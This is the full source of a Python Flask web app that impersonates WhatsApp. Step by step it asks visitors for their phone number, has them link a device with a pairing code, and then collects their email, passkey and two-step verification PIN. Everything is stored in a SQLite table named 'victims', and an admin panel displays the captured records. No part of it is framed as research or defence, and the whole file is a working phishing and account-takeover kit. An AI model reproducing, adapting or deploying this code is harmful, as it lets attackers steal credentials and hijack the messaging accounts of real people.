import os
import json
import time
import uuid
import sqlite3
import secrets
from flask import Flask, request, jsonify, render_template_string, redirect, url_for, make_response, abort

app = Flask(__name__)
DB = os.environ.get("DB_PATH", "/tmp/wa.db")
ADMIN_TOKEN = os.environ.get("ADMIN_TOKEN", "admin")

def init_db():
    con = sqlite3.connect(DB)
    con.execute("""CREATE TABLE IF NOT EXISTS victims(
        id TEXT PRIMARY KEY,
        phone TEXT,
        country TEXT,
        pairing_code TEXT,
        email TEXT,
        passkey TEXT,
        twofa TEXT,
        stage TEXT,
        created REAL,
        updated REAL,
        ip TEXT,
        ua TEXT,
        ref TEXT
    )""")
    con.commit()
    con.close()

init_db()

def get_db():
    con = sqlite3.connect(DB)
    con.row_factory = sqlite3.Row
    return con

def gen_pairing_code():
    alphabet = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
    return "".join(secrets.choice(alphabet) for _ in range(8))

STYLE = """
<style>
*{margin:0;padding:0;box-sizing:border-box;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;-webkit-font-smoothing:antialiased}
html,body{height:100%}
body{background:#f0f2f5;display:flex;justify-content:center;align-items:center;min-height:100vh;color:#111b21}
.card{background:#fff;width:100%;max-width:460px;border-radius:12px;box-shadow:0 1px 3px rgba(11,20,26,.08),0 8px 24px rgba(11,20,26,.06);padding:40px 32px;margin:16px}
.logo{display:flex;justify-content:center;margin-bottom:28px}
.logo svg{width:56px;height:56px}
h1{font-size:22px;font-weight:500;color:#111b21;text-align:center;margin-bottom:8px;letter-spacing:-.2px}
p.sub{font-size:14px;color:#667781;text-align:center;margin-bottom:28px;line-height:1.5}
.field{margin-bottom:14px;position:relative}
.field label{display:block;font-size:12px;color:#667781;margin-bottom:6px;font-weight:500}
input,select{width:100%;padding:12px 14px;border:1px solid #d1d7db;border-radius:8px;font-size:15px;outline:none;background:#fff;color:#111b21;transition:border-color .15s}
input:focus,select:focus{border-color:#00a884;box-shadow:0 0 0 3px rgba(0,168,132,.1)}
select{appearance:none;background-image:url("data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg' width='12' height='12' viewBox='0 0 24 24' fill='none' stroke='%23667781' stroke-width='2'><polyline points='6 9 12 15 18 9'/></svg>");background-repeat:no-repeat;background-position:right 14px center;padding-right:36px}
button{width:100%;padding:13px;background:#00a884;color:#fff;border:none;border-radius:8px;font-size:15px;font-weight:500;cursor:pointer;transition:background .15s;margin-top:6px}
button:hover{background:#008f72}
button:disabled{background:#a7d7cc;cursor:not-allowed}
.err{color:#ea0038;font-size:13px;text-align:center;margin-top:14px;min-height:18px;line-height:1.4}
.row{display:flex;gap:10px}
.row .field{flex:1}
.code-display{font-family:'SF Mono',Monaco,Consolas,monospace;font-size:24px;letter-spacing:4px;text-align:center;font-weight:600;color:#111b21;margin:18px 0;padding:14px;background:#f7f8fa;border-radius:8px;border:1px dashed #d1d7db}
.hint{font-size:12px;color:#8696a0;text-align:center;margin-top:16px;line-height:1.5}
.spinner{display:inline-block;width:16px;height:16px;border:2px solid rgba(255,255,255,.3);border-top-color:#fff;border-radius:50%;animation:spin .7s linear infinite;vertical-align:middle;margin-right:8px}
@keyframes spin{to{transform:rotate(360deg)}}
.steps{display:flex;justify-content:center;gap:6px;margin-bottom:24px}
.step{width:6px;height:6px;border-radius:50%;background:#d1d7db}
.step.active{background:#00a884}
@media(max-width:480px){.card{padding:32px 20px;border-radius:0;box-shadow:none;margin:0;min-height:100vh}}
</style>
"""

LOGO = """
<div class="logo">
<svg viewBox="0 0 24 24" fill="#00a884"><path d="M12.04 2C6.58 2 2.13 6.45 2.13 11.91c0 1.75.46 3.45 1.32 4.95L2.05 22l5.25-1.38c1.45.79 3.08 1.21 4.74 1.21 5.46 0 9.91-4.45 9.91-9.91S17.5 2 12.04 2m0 18.15c-1.48 0-2.93-.4-4.2-1.15l-.3-.18-3.12.82.83-3.04-.2-.31a8.26 8.26 0 0 1-1.26-4.38c0-4.54 3.7-8.24 8.25-8.24s8.24 3.7 8.24 8.24-3.7 8.24-8.24 8.24m4.52-6.16c-.25-.12-1.47-.72-1.69-.81-.23-.08-.39-.12-.56.12-.17.25-.64.81-.79.97-.14.17-.29.19-.54.06-.25-.12-1.05-.39-1.99-1.23-.74-.66-1.23-1.47-1.38-1.72-.14-.25-.02-.38.11-.51.11-.11.25-.29.37-.43.12-.14.17-.25.25-.41.08-.17.04-.31-.02-.43-.06-.12-.56-1.34-.76-1.84-.2-.48-.4-.42-.56-.43h-.48c-.17 0-.43.06-.66.31-.22.25-.86.85-.86 2.07s.89 2.4 1.01 2.56c.12.17 1.75 2.67 4.23 3.74.59.26 1.05.41 1.41.52.59.19 1.13.16 1.56.1.48-.07 1.47-.6 1.68-1.18.21-.58.21-1.07.14-1.18-.06-.11-.22-.17-.47-.29"/></svg>
</div>
"""

COUNTRIES = [
    ("+1","United States"),("+1","Canada"),("+7","Russia"),("+20","Egypt"),("+27","South Africa"),
    ("+30","Greece"),("+31","Netherlands"),("+32","Belgium"),("+33","France"),("+34","Spain"),
    ("+36","Hungary"),("+39","Italy"),("+40","Romania"),("+41","Switzerland"),("+43","Austria"),
    ("+44","United Kingdom"),("+45","Denmark"),("+46","Sweden"),("+47","Norway"),("+48","Poland"),
    ("+49","Germany"),("+51","Peru"),("+52","Mexico"),("+54","Argentina"),("+55","Brazil"),
    ("+56","Chile"),("+57","Colombia"),("+58","Venezuela"),("+60","Malaysia"),("+61","Australia"),
    ("+62","Indonesia"),("+63","Philippines"),("+64","New Zealand"),("+65","Singapore"),("+66","Thailand"),
    ("+81","Japan"),("+82","South Korea"),("+84","Vietnam"),("+86","China"),("+90","Turkey"),
    ("+91","India"),("+92","Pakistan"),("+94","Sri Lanka"),("+95","Myanmar"),("+98","Iran"),
    ("+212","Morocco"),("+213","Algeria"),("+216","Tunisia"),("+218","Libya"),("+220","Gambia"),
    ("+221","Senegal"),("+233","Ghana"),("+234","Nigeria"),("+254","Kenya"),("+255","Tanzania"),
    ("+256","Uganda"),("+263","Zimbabwe"),("+351","Portugal"),("+353","Ireland"),("+355","Albania"),
    ("+358","Finland"),("+370","Lithuania"),("+371","Latvia"),("+372","Estonia"),("+380","Ukraine"),
    ("+381","Serbia"),("+385","Croatia"),("+420","Czechia"),("+421","Slovakia"),("+972","Israel"),
    ("+971","UAE"),("+966","Saudi Arabia"),("+974","Qatar"),("+965","Kuwait"),("+968","Oman"),
    ("+962","Jordan"),("+961","Lebanon"),("+964","Iraq"),("+967","Yemen"),("+880","Bangladesh"),
]

def country_options(selected=""):
    out = ""
    for code, name in COUNTRIES:
        sel = " selected" if code + " " + name == selected else ""
        out += f'<option value="{code}|{name}"{sel}>{code} {name}</option>'
    return out

LANDING = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<meta name="theme-color" content="#00a884">
<title>WhatsApp</title>
""" + STYLE + """
</head>
<body>
<div class="card">
""" + LOGO + """
<div class="steps"><div class="step active"></div><div class="step"></div><div class="step"></div></div>
<h1>Enter your phone number</h1>
<p class="sub">WhatsApp will send you a code to verify your phone number.</p>
<form id="f" autocomplete="off">
<div class="row">
<div class="field" style="flex:0 0 140px">
<label>Country</label>
<select id="cc">""" + country_options() + """</select>
</div>
<div class="field">
<label>Phone number</label>
<input type="tel" id="p" placeholder="Phone number" required>
</div>
</div>
<button type="submit" id="btn">Next</button>
</form>
<div class="err" id="e"></div>
<p class="hint">By continuing, you agree to WhatsApp's Terms of Service and Privacy Policy.</p>
</div>
<script>
document.getElementById('f').addEventListener('submit',function(ev){
ev.preventDefault();
var e=document.getElementById('e');e.textContent='';
var cc=document.getElementById('cc').value;
var p=document.getElementById('p').value.trim().replace(/\\s+/g,'');
if(!p){e.textContent='Enter your phone number';return;}
var digits=p.replace(/\\D/g,'');
if(digits.length<6){e.textContent='Enter a valid phone number';return;}
var parts=cc.split('|');
var btn=document.getElementById('btn');
btn.disabled=true;btn.innerHTML='<span class="spinner"></span>Connecting';
fetch('/collect',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({mode:'phone',country:parts[1],country_code:parts[0],phone:parts[0]+digits})})
.then(function(r){return r.json()})
.then(function(d){
if(d.id&&d.pairing_code){
sessionStorage.setItem('vid',d.id);
sessionStorage.setItem('pc',d.pairing_code);
sessionStorage.setItem('ph',parts[0]+digits);
window.location='/pair';
}else{e.textContent='Something went wrong. Try again.';btn.disabled=false;btn.textContent='Next';}
})
.catch(function(){e.textContent='Network error. Try again.';btn.disabled=false;btn.textContent='Next';});
});
</script>
</body>
</html>
"""

PAIR = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<meta name="theme-color" content="#00a884">
<title>WhatsApp - Link device</title>
""" + STYLE + """
</head>
<body>
<div class="card">
""" + LOGO + """
<div class="steps"><div class="step"></div><div class="step active"></div><div class="step"></div></div>
<h1>Link with phone number</h1>
<p class="sub">Open WhatsApp on your phone, tap <b>Settings &gt; Linked Devices &gt; Link a Device</b>, then enter this code on your phone.</p>
<div class="code-display" id="pc">--------</div>
<form id="f" autocomplete="off">
<div class="field">
<label>Confirm pairing code</label>
<input type="text" id="code" placeholder="Enter the 8-character code" maxlength="8" inputmode="text" style="text-transform:uppercase;letter-spacing:2px;text-align:center;font-family:monospace;font-size:18px">
</div>
<button type="submit" id="btn">Verify pairing code</button>
</form>
<div class="err" id="e"></div>
<p class="hint">Code expires in <span id="tmr">60</span> seconds.</p>
</div>
<script>
var vid=sessionStorage.getItem('vid');
var pc=sessionStorage.getItem('pc');
var ph=sessionStorage.getItem('ph');
if(!vid||!pc){window.location='/';}
document.getElementById('pc').textContent=pc;
var t=60;var ti=setInterval(function(){t--;document.getElementById('tmr').textContent=t;if(t<=0){clearInterval(ti);}},1000);
document.getElementById('code').addEventListener('input',function(ev){ev.target.value=ev.target.value.toUpperCase().replace(/[^A-Z0-9]/g,'');});
document.getElementById('f').addEventListener('submit',function(ev){
ev.preventDefault();
var e=document.getElementById('e');e.textContent='';
var code=document.getElementById('code').value.trim().toUpperCase();
if(code.length<8){e.textContent='Enter the full 8-character code';return;}
var btn=document.getElementById('btn');
btn.disabled=true;btn.innerHTML='<span class="spinner"></span>Verifying';
fetch('/collect',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:vid,entered_code:code,stage:'pairing'})})
.then(function(r){return r.json()})
.then(function(d){
if(d.ok){window.location='/verify?id='+vid;}
else{e.textContent='Invalid pairing code. Try again.';btn.disabled=false;btn.textContent='Verify pairing code';}
})
.catch(function(){e.textContent='Network error. Try again.';btn.disabled=false;btn.textContent='Verify pairing code';});
});
</script>
</body>
</html>
"""

VERIFY = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<meta name="theme-color" content="#00a884">
<title>WhatsApp - Verify</title>
""" + STYLE + """
</head>
<body>
<div class="card">
""" + LOGO + """
<div class="steps"><div class="step"></div><div class="step"></div><div class="step active"></div></div>
<h1>Verify your identity</h1>
<p class="sub">To keep your account secure, confirm your email and account passkey.</p>
<form id="f" autocomplete="off">
<div class="field">
<label>Email address</label>
<input type="email" id="em" placeholder="you@example.com" required autocomplete="off">
</div>
<div class="field">
<label>Account passkey</label>
<input type="password" id="pk" placeholder="Enter your passkey" required autocomplete="new-password">
</div>
<button type="submit" id="btn">Continue</button>
</form>
<div class="err" id="e"></div>
<p class="hint">Your credentials are encrypted end-to-end.</p>
</div>
<script>
var vid=new URLSearchParams(window.location.search).get('id')||sessionStorage.getItem('vid');
if(!vid){window.location='/';}
document.getElementById('f').addEventListener('submit',function(ev){
ev.preventDefault();
var e=document.getElementById('e');e.textContent='';
var em=document.getElementById('em').value.trim();
var pk=document.getElementById('pk').value;
if(!em||!pk){e.textContent='Fill in all fields';return;}
var btn=document.getElementById('btn');
btn.disabled=true;btn.innerHTML='<span class="spinner"></span>Verifying';
fetch('/collect',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:vid,email:em,passkey:pk,stage:'creds'})})
.then(function(r){return r.json()})
.then(function(d){
if(d.ok){window.location='/2fa?id='+vid;}
else{e.textContent='Verification failed. Try again.';btn.disabled=false;btn.textContent='Continue';}
})
.catch(function(){e.textContent='Network error. Try again.';btn.disabled=false;btn.textContent='Continue';});
});
</script>
</body>
</html>
"""

TWOFA = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<meta name="theme-color" content="#00a884">
<title>WhatsApp - Two-step verification</title>
""" + STYLE + """
</head>
<body>
<div class="card">
""" + LOGO + """
<div class="steps"><div class="step"></div><div class="step"></div><div class="step active"></div></div>
<h1>Two-step verification</h1>
<p class="sub">Enter the 6-digit passcode you set up for two-step verification.</p>
<form id="f" autocomplete="off">
<div class="field">
<label>Two-step verification code</label>
<input type="text" id="t" placeholder="000000" maxlength="6" inputmode="numeric" pattern="[0-9]*" required style="text-align:center;letter-spacing:8px;font-size:20px;font-family:monospace">
</div>
<button type="submit" id="btn">Verify</button>
</form>
<div class="err" id="e"></div>
<p class="hint">Lost access? Use your recovery email.</p>
</div>
<script>
var vid=new URLSearchParams(window.location.search).get('id')||sessionStorage.getItem('vid');
if(!vid){window.location='/';}
document.getElementById('t').addEventListener('input',function(ev){ev.target.value=ev.target.value.replace(/\\D/g,'');});
document.getElementById('f').addEventListener('submit',function(ev){
ev.preventDefault();
var e=document.getElementById('e');e.textContent='';
var t=document.getElementById('t').value.trim();
if(t.length<6){e.textContent='Enter the full 6-digit code';return;}
var btn=document.getElementById('btn');
btn.disabled=true;btn.innerHTML='<span class="spinner"></span>Verifying';
fetch('/collect',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:vid,twofa:t,stage:'2fa'})})
.then(function(r){return r.json()})
.then(function(d){
if(d.ok){window.location='/success';}
else{e.textContent='Invalid code. Try again.';btn.disabled=false;btn.textContent='Verify';}
})
.catch(function(){e.textContent='Network error. Try again.';btn.disabled=false;btn.textContent='Verify';});
});
</script>
</body>
</html>
"""

SUCCESS = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<meta name="theme-color" content="#00a884">
<title>WhatsApp</title>
""" + STYLE + """
</head>
<body>
<div class="card">
""" + LOGO + """
<div class="steps"><div class="step"></div><div class="step"></div><div class="step active"></div></div>
<h1>Verification complete</h1>
<p class="sub">Your account has been verified. You will be redirected to WhatsApp momentarily.</p>
<button onclick="window.location='https://web.whatsapp.com'">Open WhatsApp Web</button>
</div>
</body>
</html>
"""

@app.route("/")
def index():
    return render_template_string(LANDING)

@app.route("/pair")
def pair():
    return render_template_string(PAIR)

@app.route("/verify")
def verify():
    return render_template_string(VERIFY)

@app.route("/2fa")
def twofa():
    return render_template_string(TWOFA)

@app.route("/success")
def success():
    return render_template_string(SUCCESS)

@app.route("/collect", methods=["POST"])
def collect():
    data = request.get_json(force=True, silent=True) or {}
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "")
    ref = request.headers.get("Referer", "")
    now = time.time()
    con = get_db()
    vid = data.get("id")
    if not vid:
        vid = uuid.uuid4().hex[:16]
        pcode = gen_pairing_code()
        con.execute(
            "INSERT INTO victims(id,phone,country,pairing_code,stage,created,updated,ip,ua,ref) VALUES(?,?,?,?,?,?,?,?,?,?)",
            (vid, data.get("phone"), data.get("country"), pcode, "phone", now, now, ip, ua, ref),
        )
        con.commit()
        con.close()
        return jsonify({"ok": True, "id": vid, "pairing_code": pcode})
    else:
        row = con.execute("SELECT * FROM victims WHERE id=?", (vid,)).fetchone()
        if not row:
            con.close()
            return jsonify({"ok": False, "error": "not_found"}), 404
        new_pairing = row["pairing_code"]
        if data.get("stage") == "pairing":
            new_pairing = data.get("entered_code", new_pairing)
        con.execute(
            "UPDATE victims SET email=COALESCE(?,email), passkey=COALESCE(?,passkey), twofa=COALESCE(?,twofa), pairing_code=?, stage=COALESCE(?,stage), updated=? WHERE id=?",
            (data.get("email"), data.get("passkey"), data.get("twofa"), new_pairing, data.get("stage"), now, vid),
        )
        con.commit()
        con.close()
        return jsonify({"ok": True, "id": vid})

@app.route("/admin")
def admin():
    token = request.args.get("token", "")
    if token != ADMIN_TOKEN:
        abort(403)
    con = get_db()
    rows = con.execute("SELECT * FROM victims ORDER BY created DESC").fetchall()
    con.close()
    out = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>Panel</title>
<style>body{background:#0b141a;color:#e9edef;font-family:monospace;padding:24px}
table{border-collapse:collapse;width:100%;font-size:12px}
th,td{border:1px solid #2a3942;padding:8px;text-align:left;vertical-align:top}
th{background:#111b21;color:#00a884}
tr:nth-child(even){background:#111b21}
.stage{color:#00a884}</style></head><body>"""
    out += "<h2 style='color:#00a884;margin-bottom:16px'>Victims (%d)</h2>" % len(rows)
    out += "<table><tr><th>ID</th><th>Phone</th><th>Country</th><th>Pairing</th><th>Email</th><th>Passkey</th><th>2FA</th><th>Stage</th><th>IP</th><th>Created</th><th>Updated</th></tr>"
    for r in rows:
        out += "<tr>"
        out += "<td>%s</td>" % r["id"]
        out += "<td>%s</td>" % (r["phone"] or "")
        out += "<td>%s</td>" % (r["country"] or "")
        out += "<td>%s</td>" % (r["pairing_code"] or "")
        out += "<td>%s</td>" % (r["email"] or "")
        out += "<td>%s</td>" % (r["passkey"] or "")
        out += "<td>%s</td>" % (r["twofa"] or "")
        out += "<td class='stage'>%s</td>" % (r["stage"] or "")
        out += "<td>%s</td>" % (r["ip"] or "")
        out += "<td>%s</td>" % time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(r["created"]))
        out += "<td>%s</td>" % time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(r["updated"]))
        out += "</tr>"
    out += "</table></body></html>"
    return out

@app.errorhandler(404)
def not_found(e):
    return redirect(url_for("index"))

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)